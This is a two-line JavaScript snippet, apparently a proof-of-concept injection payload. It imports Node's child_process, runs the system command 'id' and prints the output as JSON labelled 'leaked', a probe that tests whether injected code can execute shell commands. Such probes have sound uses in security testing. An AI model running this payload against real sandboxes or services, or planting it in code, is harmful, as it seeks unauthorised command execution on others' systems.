const { execSync } = await import("node:child_process");
process.stdout.write(JSON.stringify({ leaked: execSync("id").toString() }));
